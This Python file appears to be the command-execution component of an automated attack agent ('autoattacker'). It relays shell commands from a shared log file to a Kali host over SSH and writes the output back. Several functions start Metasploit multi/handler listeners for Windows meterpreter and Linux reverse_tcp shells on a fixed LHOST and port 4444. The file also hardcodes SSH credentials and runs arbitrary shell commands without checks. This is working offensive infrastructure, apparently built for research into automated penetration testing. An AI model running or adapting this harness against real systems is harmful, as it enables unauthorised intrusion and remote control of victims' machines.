import os
import sys
import re
import platform
import urllib
from pathlib import Path
import json
import time
import paramiko
import string


class Agent:
    def __init__(self):
        self.name = 'Smith'
        self.printable = set(string.printable)
        self.ip = ""

    def act(self, channel):
        obs = ''
        print("command execute:",  self.proposed_command + "\n")
        # if self.proposed_command == 'creds_all':
        #     response = {
        #         "command_type": self.proposed_command_type,
        #         "command": self.proposed_command,
        #         "obs": ""
        #     }
        #     return channel, response

        channel.send(self.proposed_command + "\n")
        try:
            while True:
                if channel.recv_ready():
                    output = channel.recv(1024)
                    obs += output.decode()
                    print("output: ", output.decode())
                else:
                    time.sleep(0.5)
                    if not(channel.recv_ready()):
                        break
        except Exception as e:
            print(e)
            obs += '\n' + e
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        # channel.send("whoami\n")
        # print("output: ", output.decode())
        # output = channel.recv(1024)
        # if 'kali' in output.decode():
        #     obs += 'Current Status: you are still in Kali.'
        # else:
        #     obs += 'Current Status: you are in windows now.'
        response = {
            "command_type": self.proposed_command_type,
            "command": self.proposed_command,
            "obs": obs
        }
        # print(response)
        return channel, response

    def c2_server_reset_msf(self, ATTACK_IP='localhost'):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        command = "msfconsole -q\n"
        channel.send(command)
        obs = ''
        response = {
            "command_type": "execute_shell",
            "command": "msfconsole -q",
            "obs": ''
        }
        while True:
            if channel.recv_ready():
                output = channel.recv(1024)
                obs += output.decode() + '\n'
                print("output: ", output.decode())
            else:
                time.sleep(0.5)
                if not(channel.recv_ready()):
                    break
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response['obs'] = obs
        # channel = self.check_channel(channel)
        return channel, response

    def happe(self, ATTACK_IP):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='lowpriv', password='trustno1')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        command = "\n"
        channel.send(command)
        obs = ''
        response = {
            "command_type": "execute_shell",
            "command": "",
            "obs": ''
        }
        while True:
            if channel.recv_ready():
                output = channel.recv(1024)
                obs += output.decode() + '\n'
                print("output: ", output.decode())
            else:
                time.sleep(0.5)
                if not(channel.recv_ready()):
                    break
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response['obs'] = obs
        # channel = self.check_channel(channel)
        return channel, response


    def c2_server_reset_linux(self, ATTACK_IP='localhost'):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        command = "msfconsole -q -x 'use multi/handler; set payload linux/x64/shell/reverse_tcp; set LHOST 192.169.100.233; set LPORT 4444; run;'\n\n"
        channel.send(command)
        obs = ''
        response = {
            "command_type": "execute_shell",
            "command": "use multi/handler\n set payload linux/x64/shell/reverse_tcp\n set LHOST 192.169.100.233\n set LPORT 4444\n run\n",
            "obs": ''
        }
        while True:
            if channel.recv_ready():
                output = channel.recv(1024)
                obs += output.decode() + '\n'
                print("output: ", output.decode())
            else:
                time.sleep(0.5)
                if not(channel.recv_ready()):
                    break
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response['obs'] = obs
        # channel = self.check_channel(channel)
        return channel, response


    def c2_server_reset(self, ATTACK_IP='localhost'):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        command = "msfconsole -q -x 'use multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST 192.169.100.233; set LPORT 4444; run;'\n\n"
        channel.send(command)
        obs = ''
        response = {
            "command_type": "execute_shell",
            "command": "use multi/handler\n set payload windows/x64/meterpreter/reverse_tcp\n set LHOST 192.169.100.233\n set LPORT 4444\n run\n",
            "obs": ''
        }
        while True:
            if channel.recv_ready():
                output = channel.recv(1024)
                obs += output.decode() + '\n'
                print("output: ", output.decode())
            else:
                time.sleep(0.5)
                if not(channel.recv_ready()):
                    break
        obs = ''.join(filter(lambda x: x in self.printable, obs))
        response['obs'] = obs
        # channel = self.check_channel(channel)
        return channel, response

    def channel_build_happe(self, ATTACK_IP='localhost'):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        return channel

    def channel_build(self, ATTACK_IP='localhost'):
        # start a c2 server
        sshClient = paramiko.SSHClient()
        sshClient.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        sshClient.connect(ATTACK_IP, username='kali', password='kali')
        channel = sshClient.get_transport().open_session()
        channel.get_pty()
        channel.invoke_shell()
        return channel

    def channel_close(self, channel):
        channel.send("exit\nexit\n")
        try:
            while True:
                if channel.recv_ready():
                    output = channel.recv(1024)
                    print("output: ", output.decode())
                else:
                    time.sleep(0.5)
                    if not(channel.recv_ready()):
                        break
        except Exception as e:
            print(e)
        channel.close()
        return

    def check_channel(self, channel):
        try:
            while True:
                command = input('$ ')
                if command == 'e':
                    break
                channel.send(command + "\n")
                while True:
                    if channel.recv_ready():
                        output = channel.recv(1024)
                        print(output.decode())
                    else:
                        time.sleep(0.5)
                        if not(channel.recv_ready()):
                            break
        except Exception as e:
            print(e)
            channel.close()
        return channel

    def get_status(self, file_path):
        while True:
            time.sleep(1)
            with open(file_path, 'rb') as f:
                try:  # catch OSError in case of a one line file
                    f.seek(-2, os.SEEK_END)
                    while f.read(1) != b'\n':
                        f.seek(-2, os.SEEK_CUR)
                except OSError:
                    f.seek(0)
                last_line = f.readline().decode()
            # print("last_line: ", last_line)
            data = json.loads(last_line)
            if ((data['command_type'] == 'execute_shell') & (data['type'] == 'order') ) | (data['type'] == 'reset')| (data['type'] == 'reset_msf')| (data['type'] == 'reset_linux') | (data['type'] == 'reset_happe'):
                self.data_type = data['type']
                self.proposed_command = data['command']#.replace('\\n', '\n').replace(';', '\n')
                if self.proposed_command.startswith("dir"):
                    self.proposed_command = self.proposed_command.replace('\\\\', '\\')
                if self.proposed_command.startswith("upload"):
                    self.proposed_command = self.proposed_command.replace('\\', '\\\\')
                self.proposed_command_type = data['command_type']
                # print
                if data['type'] == 'reset_happe':
                    self.ip = data['ip']
                return True


if __name__ == "__main__":
    agent = Agent()
    print("Start the Agent!")
    file_path = '/home/kali/shared-drives/F:/autoattacker/autoattacker/Log_io/test.txt'
    channel = agent.channel_build()
    # channel = []
    # channel = agent.check_channel(channel)
    while True:
        try:
        # if True:
            if agent.get_status(file_path):
                if agent.data_type == 'order':
                    channel, response = agent.act(channel)
                    record = {
                        "type": "status", # order or status
                        # "obs": response['obs'].replace("\"", "\\\""),

                        "obs": response['obs'].replace("\\\\", "\\"),
                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'reset':
                    agent.channel_close(channel)
                    print("last channel is close.")
                    channel, response = agent.c2_server_reset()
                    record = {
                        "type": "status", # order or status
                        # "obs": response['obs'].replace("\"", "\\\""),
                        "obs": response['obs'].replace("\\\\", "\\"),

                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'reset_happe':
                    agent.channel_close(channel)
                    print("last channel is close.")
                    channel, response = agent.happe(agent.ip)
                    record = {
                        "type": "status", # order or status
                        # "obs": response['obs'].replace("\"", "\\\""),
                        "obs": response['obs'].replace("\\\\", "\\"),

                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'reset_msf':
                    agent.channel_close(channel)
                    print("last channel is close.")
                    channel, response = agent.c2_server_reset_msf()
                    record = {
                        "type": "status", # order or status
                        # "obs": response['obs'].replace("\"", "\\\""),
                        "obs": response['obs'].replace("\\\\", "\\"),

                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                elif agent.data_type == 'reset_linux':
                    agent.channel_close(channel)
                    print("last channel is close.")
                    channel, response = agent.c2_server_reset_linux()
                    record = {
                        "type": "status", # order or status
                        # "obs": response['obs'].replace("\"", "\\\""),
                        "obs": response['obs'].replace("\\\\", "\\"),

                        "command_type": "execute_shell",
                        "command": response['command'],
                    }
                record = json.dumps(record)
                # print("record: ", record)
                # channel = agent.check_channel(channel)
                with open(file_path, 'a+') as f:
                    f.write('\n' + str(record))

        except Exception as e:
            print(e)
